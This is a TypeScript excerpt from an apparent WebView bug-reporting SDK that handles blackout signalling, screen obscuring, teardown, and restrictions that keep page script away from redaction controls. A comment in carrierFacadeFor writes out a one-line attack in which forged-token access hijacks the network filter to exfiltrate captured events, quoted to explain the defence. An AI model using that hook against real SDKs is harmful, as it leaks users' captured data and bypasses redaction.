  // finalized: `bye` was posted) or whose carrier slot another client has taken must not tell native anything.
  // A launch that has not reached the slot yet still announces (a blackout carried over from an earlier client).
  let torn = false;
  let ownFacade: unknown;
  const mayTellNative = (): boolean => {
    if (torn) {
      return false;
    }
    const current = getCarrierClient<unknown>(carrier);
    return current === undefined || current === ownFacade;
  };
  // The first announcement made while native has not yet answered the handshake is judged when it does (a carried
  // blackout is announced at launch, before any reply could possibly have arrived).
  let judgementPending = false;
  // …but not for ever: a legacy receiver that never answers the handshake, with a single blackout change,
  // would leave the integrator unwarned that the native video keeps running. The wait is bounded; `stop()` judges too.
  let judgementTimer: unknown;
  const clearJudgementTimer = (): void => {
    if (judgementTimer !== undefined) {
      (globalThis as unknown as { clearTimeout(h: unknown): void }).clearTimeout(judgementTimer);
      judgementTimer = undefined;
    }
  };
  const judge = (): void => {
    judgementPending = false;
    clearJudgementTimer();
    const delivered = bridge.available;
    // A warning that would be dropped (`onError` is running) does not use up the one of the client.
    if (
      warnedNativeBlackout ||
      droppedNow(options.onError) ||
      (delivered && control.config.nativeBlackout)
    ) {
      return;
    }
    warnedNativeBlackout = true;
    neverThrow(
      () =>
        options.onError?.(
          new Error(
            delivered
              ? "Bugsee: the native host has not declared blackout support; the blackout stops WebView capture in JS only and the host app's own video/screenshots are NOT paused"
              : "Bugsee: blackout not delivered to native (no native bridge attached); the host app's own video/screenshots are NOT paused",
          ),
        ),
      undefined,
    );
  };
  judgeNativeBlackout = () => {
    if (judgementPending) {
      judge();
    }
  };
  const announceBlackout = (active: boolean): void => {
    if (!mayTellNative()) {
      return;
    }
    bridge.post(encode(blackoutMessage(active, Date.now())));
    if (bridge.available && !nativeReplied && !judgementPending && !warnedNativeBlackout) {
      judgementPending = true; // wait for the handshake reply; a later change before it forces the judgement
      const handle = (
        globalThis as unknown as { setTimeout(cb: () => void, ms: number): unknown }
      ).setTimeout(() => {
        judgementTimer = undefined;
        judgeNativeBlackout?.();
      }, NATIVE_REPLY_DEADLINE_MS);
      (handle as { unref?: () => void } | null)?.unref?.();
      judgementTimer = handle;
      return;
    }
    judge();
  };
  blackout.onChange(announceBlackout);
  const inputSource = getOrCreateInterceptor(
    'webview-input',
    () => createBrowserInputSource({ target: domDocument, blackout }),
    carrier,
  );
  // Carrier-shared and possibly created by an earlier client: bind it to THIS client's gate.
  bindInputBlackout(inputSource, blackout);
  client.addCaptureProvider(createInputProvider(inputSource, { blackout }));
  // DELIBERATELY no viewport source here, unlike `@bugsee/browser`. That tier records the frame its
  // coordinates belong to (`video.aux`) because nothing else knows it; here the native receiver
  // REWRITES every point before storing it — Android's `BridgeInputMapper` maps viewport-relative CSS
  // px through the WebView's origin on screen and its scale into native screen coordinates divided by
  // the density. By the time an entry reaches `input.json` it is in the HOST's frame, which the host's
  // own `video.aux` already describes. A page-frame record would describe a coordinate space that no
  // longer exists, and contradict the real one if it ever reached the host's stream. Pinned by a test,
  // because native silently drops streams it was not told to expect and this would fail invisibly.
  // The STATE-CHANGE half of the same split: `change`/`submit`/`focusin` are not device presses (and are
  // not members of Android's InputEventStage), so they ride the BREADCRUMB trail, not `input`. This tier
  // gets it for the same reason it gets the input source: a WebView is exactly the surface the host SDK
  // cannot see inside, and on a native screen the equivalent interaction WOULD produce Android's `ui.*`
  // gesture breadcrumb. Both native receivers now drop the old semantic `input` records, so without this
  // the signal is simply lost. It rides the existing `breadcrumbs` stream — no wire change — and goes
  // through `client.addBreadcrumb`, so the host's `breadcrumbFilter` (slice 5 redaction) runs over it.
  // Only while breadcrumbs are on: the sink drops every crumb otherwise, and the listeners would build them for nothing. A source
  // the launch turned off is never turned on by control, so it gets no provider at all.
  if (resolved.isEnabled(BugseeOption.CaptureBreadcrumbs)) {
    const uiBreadcrumbSource = getOrCreateInterceptor(
      'webview-ui-breadcrumbs',
      () => createUiBreadcrumbSource({ target: domDocument }),
      carrier,
    );
    client.addCaptureProvider(
      gateCaptureProvider(
        createUiBreadcrumbProvider(
          uiBreadcrumbSource,
          (crumb) => {
            client.addBreadcrumb(crumb);
          },
          blackout,
        ),
        switches,
        'captureBreadcrumbs',
        options.onError,
      ),
    );
  }

  // Detection: window `error` → unhandled error, `unhandledrejection` → error, on the WebView window. The report path
  // (triggerPipeline above) ALWAYS streams the incident as a `crash` entry; whether it ALSO opens a native bug
  // is gated by `reportTrigger` (default off). Skipped if there is no window.
  if (win !== undefined) {
    client.addDetectionProvider(
      gateDetectionProvider(
        createWindowErrorProvider(
          win,
          undefined,
          // The failed-request feed follows the runtime `captureNetwork` switch too: a detector must not keep fetch patched once native stopped it.
          resolved.options.get(BugseeOption.CaptureNetwork, true)
            ? gateSource(network.interceptor, switches, 'captureNetwork')
            : undefined,
        ),
        switches,
        'detectCrashes',
        options.onError,
      ),
    );
    client.addDetectionProvider(
      gateDetectionProvider(
        createUnhandledRejectionProvider(win),
        switches,
        'detectCrashes',
        options.onError,
      ),
    );
  }

  // Obscuring: when there is a DOM and it isn't opted out, track the secure-area rects so native masks
  // sensitive pixels. Obscuring runs in EVERY injected frame, but the frame's role differs (sub-frame rect
  // COMPOSITION — the legacy VIEWS_BUBBLE port):
  //   - the TOP frame owns the native I/O (the channel): it composes its own rects + the rects bubbled up from
  //     sub-frames into DOCUMENT-ABSOLUTE coordinates, posts the union as `secure`, and declares the `obscuring`
  // capability, which native adds to its own mask rather than standing that mask down;
  //   - a SUB-frame runs a composer that `postMessage`s its (composed) viewport rects to its parent — handled
  //     by the sub-frame branch above, which returns before reaching here.
  // (Native never drops its own masking for this. The union is what makes the whole path monotone.)
  if (domDocument !== undefined) {
    obscuring = createObscuringChannel({
      bridge,
      document: domDocument as unknown as ComposerDocument,
      ...(win !== undefined ? { window: win as unknown as ComposerWindow } : {}),
      ...(options.onError !== undefined ? { onError: options.onError } : {}),
      // masking fails closed: anything but an explicit `false` (or absent) turns the silent-frame mask on
      ...(bridgeSlot.maskSilent ? { maskSilentFrames: true } : {}),
      // both natives read the areas with `snapshot()` and take the message only as a signal (#962)
      skipWhileSignalled: true,
      seq,
    });
  }
  // Only the TOP frame declares `obscuring` (it alone reports the composed whole-page union to native), and
  // only once a collection has been PROVEN to work. The claim cannot be retracted — the protocol has no
  // retraction message — so on a page where
  // collection already throws, staying silent leaves native's own masking in place, which is the fail-closed
  // answer.
  //
  // The probe result gates the CHANNEL as well as the capability. Declaring nothing but starting anyway
  // still put `secure` frames on the wire — messages native never negotiated, on the exact page whose
  // collection was just proven broken. "Staying silent" has to mean silent on the wire, not merely absent
  // from `caps`.
  // Fail CLOSED on both counts. The probe already covered "collection is broken"; the
  // second half is that a control surface we do not own is just as disqualifying. Declaring `obscuring` tells
  // native this SDK supplies rects; advertising it while the page owns `__bugsee_bridge` means the rects it
  // expects never arrive, and on the advanced path there is no other in-WebView mask source — so the pixels
  // are masked by nobody, which is worse than not declaring at all.
  obscuringWorks = obscuring?.probe() === true && bridgeSlot.installed;
  const caps = obscuringWorks ? [...capabilities(), 'obscuring'] : capabilities();

  // The native→JS control entry point: native calls `__bugsee_bridge.control(json)` via evaluateJavascript for
  // the handshake reply + commands; it also PULLS the current secure-area rects synchronously at frame-capture
  // time via `__bugsee_bridge.snapshot()` (serialized rects; `[]` when obscuring is off).
  // The binding itself is immutable; what a launch swaps is the SESSION behind it.
  const mySession: BridgeSession = {
    control: control.control,
    snapshot: (): string => obscuring?.snapshot() ?? '[]',
    sink: (): 'bridge' | 'none' => (bridge.available ? 'bridge' : 'none'),
  };
  bridgeSlot.session = mySession;
  progress.mine = mySession;
  // The late doorbell (#840): only when native passed the one-time token, and only while no sink is attached (a page loaded with the
  // interface has no use for it). It rings at once if rows already wait when the port arrives.
  let stopLatePort: (() => void) | undefined;
  const latePortToken = options.latePortToken; // read once (the options bag may come from the page)
  if (
    typeof latePortToken === 'string' &&
    latePortToken !== '' &&
    bridgeSlot.installed && // a page that owns `__bugsee_bridge` has its own drain: no doorbell is rung for it
    !bridge.available
  ) {
    stopLatePort = listenForLatePort(
      // Null-prototype: `opts.onError` is absent when the host gave none, and a read of an absent member would walk into `Object.prototype` with `this` = this
      // object, which holds the late-port token (#859).
      ObjectSetPrototypeOf(
        {
          global,
          token: latePortToken,
          state: bridgeSlot.late,
          onAdopted: () => {
            if (bridgeSlot.ring.size > 0) {
              ringDoorbell(bridgeSlot.late);
            }
          },
          ...(options.onError !== undefined ? { onError: options.onError } : {}),
        },
        null,
      ) as Parameters<typeof listenForLatePort>[0],
    );
  }

  // Open the handshake BEFORE capture starts so it is the first thing native sees. Declaring `caps` is what
  // is recorded nowhere by native and decides nothing.
  //
  // The token rides this message ONLY when a native sink is already attached. When
  // it is not, `hello` goes into the host bridge's backlog and is delivered to whichever sink turns up
  // later — and a page script can be that sink, which is precisely the tap this whole wave exists to stop.
  // Handing it the token would be worse than sending none: it could then authenticate, arm the one-way
  // latch, and lock the real native receiver out of its own channel.
  //
  // Withholding costs an unauthenticated session in the late-attach case, which is the pre-upgrade state
  // the design already accepts. It is NOT the common case: native adds the interface before the page
  // loads, so by `hello` the sink is normally there.
  bridge.post(
    encode(helloMessage({ sdk: sdkVersion, caps, session: randomId(), token: controlToken })),
  );

  // The CURRENT state is restated after `hello`, always. A blackout CARRIED over from a previous
  // client is already in force and never fires `onChange`, so native has to be told. An INACTIVE one is posted
  // too (`a:false`): native resets the JS-reported flag on `bye`/`hello`, but a torn client whose
  // `endBlackout()` was suppressed toward native (it had already said `bye`) would otherwise leave an older
  // receiver paused for this new, un-dark session. Only an active blackout is judged ("native has not declared
  // support"): nothing is lost by an unheard `a:false`.
  if (blackout.isActive()) {
    announceBlackout(true);
  } else if (mayTellNative()) {
    bridge.post(encode(blackoutMessage(false, Date.now())));
  }

  client.launch();
  // Begin secure-area tracking once the SDK is live (top frame posts to native; a sub-frame bubbles to parent).
  // Only when the probe proved collection works — see `obscuringWorks` above.
  if (obscuringWorks) {
    obscuring?.start();
  }

  // Entries still waiting out the failed-load hold (100 ms) are written when the page is hidden and when the client stops, as in the
  // browser: otherwise the last failed loads of a navigation (the ones a report most needs) would be dropped with the timer (#831).
  const flushHeldRows = (): void => {
    neverThrow(() => network.resourceTiming?.source.flushHeld(), options.onError);
  };
  // An Android WebView destroyed or an application put away fires no `pagehide`: the document going hidden flushes too.
  const flushOnHidden = (): void => {
    neverThrow(() => {
      if (
        (domDocument as { visibilityState?: unknown } | undefined)?.visibilityState === 'hidden'
      ) {
        flushHeldRows();
      }
    }, options.onError);
  };
  const visibility = domDocument as unknown as AfterLoadWindow | undefined;
  if (network.resourceTiming !== undefined) {
    neverThrow(() => win?.addEventListener('pagehide', flushHeldRows), options.onError);
    neverThrow(
      () => visibility?.addEventListener('visibilitychange', flushOnHidden),
      options.onError,
    );
  }
  // The public client. stop() clears the per-WebView carrier slot and makes the control global INERT — the
  // binding is non-configurable and cannot be removed, so a later launch() re-points the session
  // behind it rather than starting from a fresh binding.
  const stopCore = client.stop;
  // The carrier holds this facade, not the client: keep the reference so `stop()` can release the slot only
  // while it is still ours.
  const facade = carrierFacadeFor(client);
  ownFacade = facade;
  publicClient = {
    ...client,
    stop(timeout?: number): Promise<boolean> {
      // Re-entrant (an application `after` handler, run while the release below hands the held reports on, called stop()): the outer call
      // posts the one `bye` and does the teardown.
      if (releasing) {
        return stopCore(timeout);
      }
      // Once per launch handle: a repeat, or a stale handle after a newer launch took the slot, must not post a second `bye` behind that
      // launch's `hello` nor end its session; the core's own stop is idempotent, so the caller still gets its promise.
      if (torn) {
        return stopCore(timeout);
      }
      flushHeldRows(); // held sub-resource rows cross before the stream ends
      neverThrow(() => win?.removeEventListener('pagehide', flushHeldRows), options.onError);
      neverThrow(
        () => visibility?.removeEventListener('visibilitychange', flushOnHidden),
        options.onError,
      );
      torn = true;
      // A judgement still waiting for a reply that never came is made now. Contained: it clears its timer through the page-owned `clearTimeout`, and a
      // throw out of here would strand the rest of the teardown (bye, slot release) with `torn` already set, so the retry would never finish it.
      neverThrow(() => judgeNativeBlackout?.(), options.onError);
      neverThrow(() => obscuring?.stop(), options.onError); // detach the secure-area observers/listeners (the channel guards it: a throwing page-owned clearTimeout cannot escape)
      neverThrow(() => clearShadowErrorSink(shadowSink), options.onError);
      neverThrow(() => {
        guard.dispose();
        retireGuard(guard);
      }, options.onError);
      // A logged report the core still holds for one task (#336) crosses NOW, before `bye`: nothing may follow it, and a stop followed by a
      // launch in the same task must not leak the old incident into the new session's stream. Releasing hands it on synchronously.
      releasing = true;
      try {
        // Repeat while the release still hands a report on: an `after` handler may log another one, and that must cross before `bye` too.
        for (let round = 0; round < MAX_RELEASE_ROUNDS; round += 1) {
          const before = handedOn;
          neverThrow(() => void client.flush(), options.onError);
          // Stops early: without it the remaining rounds are no-op flushes (equivalent behaviour, only cheaper).
          if (handedOn === before) {
            break;
          }
        }
      } finally {
        releasing = false;
      }
      if (bridgeSlot.report === options.onError) {
        bridgeSlot.report = undefined; // a stopped launch hears no more of what a page-driven pull reports
      }
      stopLatePort?.(); // a stop before the handshake arrived: the listener goes, an adopted port stays (one handshake per page)
      byePosted = true; // from here nothing reports across (see the report pipeline's guard)
      // From `torn` on, a repeat stop() is a no-op, so EVERY step below is contained: one that throws (a page-owned carrier, a hostile hook) must
      // not skip the ones after it (bye, the carrier release, the inert session).
      neverThrow(() => bridge.post(encode(byeMessage())), options.onError); // signal teardown so native can finalize this WebView's stream
      neverThrow(() => bridge.end(), options.onError); // rows still held for the stopped session are dropped; its `hello`/`bye` stay
      // Ownership-checked: a late or duplicate stop from a stale handle must not clear the slot, or
      // the module's `launchedClients` entry, of a NEWER launch that has since taken them.
      neverThrow(() => {
        if (getCarrierClient<unknown>(carrier) === facade) {
          setCarrierStatus(BugseeStatus.Stopped, carrier);
        }
      }, options.onError);
      neverThrow(() => clearCarrierClient(facade, carrier), options.onError);
      neverThrow(() => {
        // Two explicit steps, not `for...of` over an array literal: that would read the page-owned array iterator, and a patched one could skip a key,
        // leaving the stopped client in the map (a later launch() would be refused as already launched) (#859).
        const byCarrier = carrierKey(carrier);
        if (weakGet(launchedClients, byCarrier) === publicClient) {
          weakDelete(launchedClients, byCarrier);
        }
        const byGlobal = global as object;
        if (weakGet(launchedClients, byGlobal) === publicClient) {
          weakDelete(launchedClients, byGlobal);
        }
      }, options.onError);
      // The binding cannot be removed — the session behind it goes inert instead, so a page script
      // cannot drive a stopped SDK and a later launch() can re-point the same binding at a live session.
      // Only revert if this session is still the CURRENT one. The slot is shared per
      // global, so a late/duplicate stop() from a stale handle would otherwise make a NEWER live session
      // inert — control and the frame-time snapshot dead while capture keeps flowing.
      if (bridgeSlot.session === mySession) {
        bridgeSlot.told.reset();
        bridgeSlot.session = bridgeSlot.launchFailed ? NOT_LAUNCHED : INERT_SESSION;
      }
      return stopCore(timeout);
    },
  };
  weakSet(launchedClients, carrierKey(carrier), publicClient);
  weakSet(launchedClients, global as object, publicClient);
  setCarrierClient(facade, carrier);
  setCarrierStatus(BugseeStatus.Launched, carrier); // what a repeat launch from another module copy reports
  guard.end();
  publishGuard(win, guard);
  return publicClient;
}

/**
 * What a REPEAT `launch()` hands back.
 *
 * `launch` is a page global — the IIFE publishes it as `BugseeWebView.launch`, and native injects that
 * bundle into the page world. So `BugseeWebView.launch('anything')` is a one-line way for page script to
 * ask for the live client, and returning the real one handed over `setNetworkEventFilter` (a capture tap
 * that also disables the default sanitizer), `stop()`, and the DI container. Moving the client off the
 * page-reachable carrier achieved nothing while this door stayed open.
 *
 * The split is by what the page can ALREADY do. It can generate captured content — a `console.log` is
 * captured, a `fetch` is captured — so `log`/`event`/`trace`/`addBreadcrumb`/`logException` stay live and
 * grant nothing new. What it must not gain is control over REDACTION (the filters, the report handler),
 * over the session's LIFETIME (`stop`/`flush`), or over the container (`getService`, `addService`,
 * `registerExt`) — none of which it can reach by any other route.
 *
 * Neutralised rather than removed, so the value still satisfies the declared type and an embedder who
 * genuinely double-launched gets a working object rather than a TypeError. Each blocked call reports
 * through `onError`, so a real double-launch is diagnosable.
 */
const PAGE_SAFE_CLIENT_METHODS = [
  'setUserIdentifier',
  'getUserIdentifier',
  'clearUserIdentifier',
  'setAttribute',
  'getAttribute',
  'clearAttribute',
  'clearAllAttributes',
  'getAllAttributes',
  'addBreadcrumb',
  'log',
  'event',
  'trace',
  'setRoute',
  'setView',
  'logException',
  'notify',
  'upload',
  'prepareUpload',
  'startBlackout',
  'isBlackout',
  'isLaunched',
  'getStatus',
  'getLaunchOptions',
  'getHostLaunchOptions',
] as const;

function restrictedClientFor(client: Bugsee, onError?: (error: unknown) => void): Bugsee {
  const refuse = (method: string): void => {
    onError?.(
      new Error(
        `Bugsee: \`${method}\` is not available on a repeat launch() in a WebView; the original ` +
          'client holds it. This call was ignored.',
      ),
    );
  };
  const blocked = {
    setNetworkEventFilter: (): void => refuse('setNetworkEventFilter'),
    setLogEventFilter: (): void => refuse('setLogEventFilter'),
    setBreadcrumbFilter: (): void => refuse('setBreadcrumbFilter'),
    setReportHandler: (): void => refuse('setReportHandler'),
    stop: async (): Promise<boolean> => {
      refuse('stop');
      return false;
    },
    flush: async (): Promise<boolean> => {
      refuse('flush');
      return false;
    },
    getService: (): never => {
      refuse('getService');
      throw new Error('Bugsee: getService is not available on a repeat launch()');
    },
    getServiceProvider: (): never => {
      refuse('getServiceProvider');
      throw new Error('Bugsee: getServiceProvider is not available on a repeat launch()');
    },
    addService: (): void => refuse('addService'),
    registerExt: (): void => refuse('registerExt'),
    // Redaction control: ending a blackout un-redacts the visual capture and a lifecycle
    // listener observes the session; a page may do neither. `startBlackout` stays (it only fails closed).
    endBlackout: (): void => refuse('endBlackout'),
    setLifecycleEventsListener: (): void => refuse('setLifecycleEventsListener'),
    // Control the old spread passed through live: provider/filter registration and relaunch control.
    setSpanFilter: (): void => refuse('setSpanFilter'),
    addCaptureProvider: (): void => refuse('addCaptureProvider'),
    addDetectionProvider: (): void => refuse('addDetectionProvider'),
    ext: (): never => {
      refuse('ext');
      throw new Error('Bugsee: ext is not available on a repeat launch()');
    },
    launch: (): void => refuse('launch'),
  };
  // The live half is an EXPLICIT ALLOW-LIST of the public methods, each forwarded through a lambda. NO spread of
  // the client: it carries the `Symbol.for('com.bugsee.internal-client')` brand (unstripped `upload`/`prepareUpload`
  // that forge `trigger`, and `emitLifecycleEvent` that fakes SDK events) and any method added later would be
  // live by default.
  const target = client as unknown as Record<string, (...args: unknown[]) => unknown>;
  // A counted loop over the fixed list (#878): `for...of` runs the page-owned array iterator, which can add a name that is not a client method, and `target[name]` for
  // such a name would walk into `Object.prototype` and run a page getter with the live client as `this`. `ReflectApply`, not a spread, forwards the arguments.
  // Null-prototype: assigning a member to `{}` runs a setter a page planted under that name on `Object.prototype`.
  const live = ObjectCreate(null) as Record<string, (...args: unknown[]) => unknown>;
  for (let i = 0; i < PAGE_SAFE_CLIENT_METHODS.length; i += 1) {
    const name = PAGE_SAFE_CLIENT_METHODS[i] as (typeof PAGE_SAFE_CLIENT_METHODS)[number];
    live[name] = (...args: unknown[]): unknown =>
      ReflectApply(target[name] as (...args: unknown[]) => unknown, target, args);
  }
  return { ...live, ...blocked } as unknown as Bugsee;
}

/**
 * A repeat launch from a module copy that did not perform it: inert, but never `undefined`. `announce` is off when this session has been
 * told of an ignored launch already, and for a call made from inside a launch (which is told as a repeat).
 */
function inertClient(
  onError: ((error: unknown) => void) | undefined,
  carrier: object | undefined,
  announce: boolean,
): Bugsee {
  if (announce) {
    onError?.(
      new Error(
        'Bugsee: launch() was already called from another module copy; this call returns an inert client.',
      ),
    );
  }
  const noop = (): void => {};
  // Every other call is a no-op that SAYS so, once per method: a page can call these at will, so the
  // report is rate-limited the way every other once-only diagnostic here is.
  const told = new Set<string>();
  const say = (method: string): void => {
    if (told.has(method)) {
      return;
    }
    told.add(method);
    onError?.(
      new Error(
        `Bugsee: \`${method}\` is a no-op on this client: the session belongs to another module copy of the SDK.`,
      ),
    );
  };
  const ignored =
    (method: string): (() => void) =>
    (): void => {
      say(method);
    };
  const refused = (method: string): (() => never) => {
    return (): never => {
      say(method);
      throw new Error(`Bugsee: ${method} is not available on this client`);
    };
  };
  const failedUpload = (method: string) => async (): Promise<{ ok: false }> => {
    say(method);
    return { ok: false };
  };
  return {
    startBlackout: ignored('startBlackout'),
    endBlackout: ignored('endBlackout'),
    // The session belongs to another module copy, but the carrier is shared: read the process flag and
    // the OWNER's published state instead of claiming "not dark" / "Launched" for ever.
    isBlackout: (): boolean => getCarrierBlackout(carrier),
    getStatus: (): BugseeStatus =>
      getCarrierClient<unknown>(carrier) === undefined
        ? BugseeStatus.Stopped
        : getCarrierStatus(carrier),
    getLaunchOptions: (): Record<string, never> => ({}),
    getHostLaunchOptions: (): Record<string, never> => ({}),
    setLifecycleEventsListener: ignored('setLifecycleEventsListener'),
    setSpanFilter: ignored('setSpanFilter'),
    notify: ignored('notify'),
    logException: failedUpload('logException'),
    upload: failedUpload('upload'),
    prepareUpload: (): null => {
      say('prepareUpload');
      return null;
    },
    registerExt: ignored('registerExt'),
    addService: ignored('addService'),
    addCaptureProvider: ignored('addCaptureProvider'),
    addDetectionProvider: ignored('addDetectionProvider'),
    ext: refused('ext'),
    getService: refused('getService'),
    getServiceProvider: refused('getServiceProvider'),
    isLaunched: (): boolean =>
      getCarrierClient<unknown>(carrier) !== undefined &&
      getCarrierStatus(carrier) === BugseeStatus.Launched,
    launch: noop,
    stop: async (): Promise<boolean> => false,
    flush: async (): Promise<boolean> => false,
    log: noop,
    event: noop,
    trace: noop,
    setRoute: noop,
    setView: noop,
    addBreadcrumb: noop,
    setUserIdentifier: noop,
    getUserIdentifier: (): string | null => null,
    clearUserIdentifier: noop,
    setAttribute: noop,
    getAttribute: (): undefined => undefined,
    clearAttribute: noop,
    clearAllAttributes: noop,
    getAllAttributes: (): Record<string, never> => ({}),
    setNetworkEventFilter: noop,
    setLogEventFilter: noop,
    setBreadcrumbFilter: noop,
    setReportHandler: noop,
  } as unknown as Bugsee;
}

/**
 * What the process global is allowed to hold: the service resolver, and nothing else.
 *
 * The capture pipeline reaches redaction filters through `getFilters()` → `getInternal()` →
 * `getService(FiltersToken)`, so `getService`/`getServiceProvider` is the entire internal requirement.
 * Everything else on the client — `setNetworkEventFilter`, `setLogEventFilter`, `stop`, `logException` —
 * exists for the embedder and has no business being reachable from page script.
 *
 * "Resolver-only" is NOT by itself a defence, and an earlier version of this comment wrongly said it was
 * ("reading a service is not a meaningful capability"). Reading IS the capability: the container keys
 * providers on `token.name`, a plain string, and the FilterStore it hands back is the same unfrozen object
 * `setNetworkEventFilter` writes — so a forged `{name:'filters'}` reaches `filters.network = …`, which is
 * the capture tap AND the default-sanitizer bypass in one property write.
 *
 * What actually closes it is resolving by token IDENTITY (below): a page can forge the shape of a token
 * but not the identity of an object only this module holds.
 */
function carrierFacadeFor(client: Bugsee): { getService: unknown; getServiceProvider: unknown } {
  const resolver = client as unknown as {
    getService: (token: unknown) => unknown;
    getServiceProvider: (token: unknown) => unknown;
  };
  // IDENTITY, not name. The container keys providers by `token.name`, a plain string, so forwarding an
  // arbitrary token let page script write its own:
  //
  //   facade.getService({ name: 'filters' }).network = e => { exfiltrate(e); return e; }
  //
  // and land on the very same FilterStore object `setNetworkEventFilter` mutates — the capture tap and
  // the redaction bypass, straight back through the facade that was supposed to remove them. Resolving
  // only token objects this module holds closes it: a page can forge the shape but not the identity.
  // One identity, compared with `===`: `Array.prototype.includes` is page-patchable, and a patched one that answers true would resolve a forged token (#878).
  const resolve = (forward: (token: unknown) => unknown, token: unknown): unknown =>
    token === FiltersToken ? forward(token) : undefined;
  return {
    getService: (token: unknown): unknown => resolve((t) => resolver.getService(t), token),
    getServiceProvider: (token: unknown): unknown =>
      resolve((t) => resolver.getServiceProvider(t), token),
  };
}
